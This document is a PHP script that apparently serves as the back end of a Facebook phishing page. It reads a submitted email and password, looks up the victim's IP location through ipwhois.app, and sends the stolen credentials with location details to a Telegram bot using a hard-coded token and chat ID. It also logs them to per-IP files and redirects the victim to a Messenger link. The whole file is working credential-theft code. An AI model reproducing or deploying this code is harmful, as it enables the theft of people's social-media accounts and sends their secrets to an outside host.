<?php
$min_seconds_between_refreshes = 3;
session_start();
if(array_key_exists("last_access", $_SESSION) && time()-$min_seconds_between_refreshes <= $_SESSION["last_access"]) 
  exit("<H1></H1>");

$_SESSION["last_access"] = time();
$email = $_POST['email'];
$password = $_POST['password'];
date_default_timezone_set('Africa/Cairo');
$date = date("Y/m/d h:i:s");
// get ip
function getUserIP()
    {
        if (isset($_SERVER["HTTP_CF_CONNECTING_IP"])) {
                  $_SERVER['REMOTE_ADDR'] = $_SERVER["HTTP_CF_CONNECTING_IP"];
                  $_SERVER['HTTP_CLIENT_IP'] = $_SERVER["HTTP_CF_CONNECTING_IP"];
        }
        $client  = @$_SERVER['HTTP_CLIENT_IP'];
        $forward = @$_SERVER['HTTP_X_FORWARDED_FOR'];
        $remote  = $_SERVER['REMOTE_ADDR'];
    
        if(filter_var($client, FILTER_VALIDATE_IP))
        {
            $ip = $client;
        }
        elseif(filter_var($forward, FILTER_VALIDATE_IP))
        {
            $ip = $forward;
        }
        else
        {
            $ip = $remote;
        }
        return $ip;
    }
 $ip = getUserIP();
// info

$api = json_decode(file_get_contents("http://ipwhois.app/json/".$ip));
$country = $api->country; 
$country_name = $api->country_name; 
$continent = $api->continent; 
$currency = $api->currency; 
$city = $api->city; 
$country_phone = $api->country_phone; 
$country_code = $api->country_code; 
$time_zone = $api->time_zone; 
$token = "8377501854:AAHcDt8hKfd29Z4AcaLH--bcPo1iIdSm2ec";
$id = "7923490281";
$msg = "
𝙷𝙸 𝙽𝙴𝚆 𝙰𝙲𝙲𝙾𝙺𝙽𝚃 𝙱𝚈 7𝙰𝙻𝙸𝙼𝙾. 
⊚--------------------------------------------⊚
• 𝙻𝙾𝙶𝙸𝙽 : `Facebook`
• 𝙴𝙼𝙰𝙸𝙻 : `$email`
• 𝙿𝙰𝚂𝚂𝙳 : `$password`
• 𝙲𝙾𝙺𝙽𝚃𝚁𝚈 : $country
• 𝙲𝙾𝙺𝙽𝚃𝚁𝚈 𝙲𝙾𝙳𝙴 : `$country_phone` $flag
• 𝙲𝙸𝚃𝚈 : $city
• 𝙸𝙿 : `$ip`
• 𝙳𝙰𝚃𝙴 : $date
⊚--------------------------------------------⊚
• By : @A7ALiMO
";
if (!file_exists("IDs/$ip/msf.txt")) {
        mkdir("IDs/$ip");
        file_put_contents("IDs/$ip/msf.txt","none");
}
$sca = file_get_contents("IDs/$ip/msf.txt");

if(strpos($sca, $messag)){
echo "<script>window.open('https://m.me/j/AbZ2nOZcPG2-4ORF/','_self');</script>";

}else{
   
file_put_contents("IDs/$ip/msf.txt", $msg . "\n\n", FILE_APPEND);
$mesg = ['chat_id'=>$id,'text'=>$msg,'parse_mode'=>"markdown",'disable_web_page_preview'=>true];
$message = http_build_query($mesg);
file_get_contents("https://api.telegram.org/bot$token/sendMessage?".$message);
echo "<script>window.open('https://m.me/j/AbZ2nOZcPG2-4ORF/','_self');</script>";
}
?>